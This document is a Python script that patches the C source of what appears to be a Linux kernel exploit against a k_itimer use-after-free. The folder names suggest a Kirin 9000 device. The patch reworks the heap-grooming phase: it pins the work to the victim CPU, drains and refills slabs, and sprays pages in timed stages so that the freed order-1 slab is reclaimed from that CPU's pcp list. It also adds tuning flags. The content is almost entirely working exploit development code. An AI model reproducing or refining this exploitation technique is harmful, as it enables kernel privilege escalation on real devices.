p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

# staged, continuous spray with parameters; pin the whole drain+spray phase to
# the victim's CPU so the discarded order-1 slab lands in *that* CPU's pcp list
# and our page faults take pages from the same pool.
s = s.replace('''    usleep(60000);
    free_prefill();
    if (g_verbose)
        dump_slab("after-drain");

    usleep((useconds_t)cfg->rcu_wait_ms * 1000);
    if (g_verbose)
        dump_slab("after-rcu");

    if (!cfg->norefill) {
        refill_free_on_cpu5(cfg->refill);
        churn_timers(CHURN);
        if (g_verbose)
            dump_slab("after-refill");
    }

    int n = 0;
    for (int stage = 0; stage < 3; stage++) {
        n = spray_pages(cfg->target, cfg->spray / 3);
        usleep(40000);
    }
    logf_("round%d: sprayed %d pages total\\n", idx, n);
    if (g_verbose)
        dump_slab("after-spray");''',
'''    /* Everything below runs on the victim's CPU: the k_itimer frees are
     * RCU-deferred, so the order-1 slab drops to the buddy/pcp lists at an
     * unpredictable moment -- and pcp pages are per-CPU, so freeing and
     * faulting on the same CPU is what lets our faults actually take it. */
    pin_cpu(5);

    free_prefill();
    if (g_verbose)
        dump_slab("after-drain");

    if (!cfg->norefill) {
        refill_free_on_cpu5(cfg->refill);
        if (g_verbose)
            dump_slab("after-refill");
    }

    /* continuous spray: any page the allocator releases during this window is
     * very likely to be handed straight back to the next fault */
    int n = 0, per = cfg->spray / (cfg->stages ? cfg->stages : 1);
    if (per < 1)
        per = 1;
    for (int stage = 0; stage < cfg->stages; stage++) {
        n = spray_pages(cfg->target, per);
        usleep((useconds_t)cfg->stage_ms * 1000);
    }
    usleep((useconds_t)cfg->rcu_wait_ms * 1000);
    n = spray_pages(cfg->target, per);
    logf_("round%d: sprayed %d pages total\\n", idx, n);
    if (g_verbose)
        dump_slab("after-spray");''')

s = s.replace('''    int refill;        /* objects in the deactivation burst */''',
              '''    int refill;        /* objects in the deactivation burst */
    int stages;        /* spray stages (interleaved with stage_ms sleeps) */
    int stage_ms;''')
s = s.replace('''    cfg.refill = 3 * TIMER_OBJS_PER_SLAB;''',
              '''    cfg.refill = 3 * TIMER_OBJS_PER_SLAB;
    cfg.stages = 30;
    cfg.stage_ms = 20;''')
s = s.replace('''        else if (!strcmp(argv[i], "--refill") && i + 1 < argc)
            cfg.refill = atoi(argv[++i]);''',
              '''        else if (!strcmp(argv[i], "--refill") && i + 1 < argc)
            cfg.refill = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--stages") && i + 1 < argc)
            cfg.stages = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--stage-ms") && i + 1 < argc)
            cfg.stage_ms = atoi(argv[++i]);''')

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
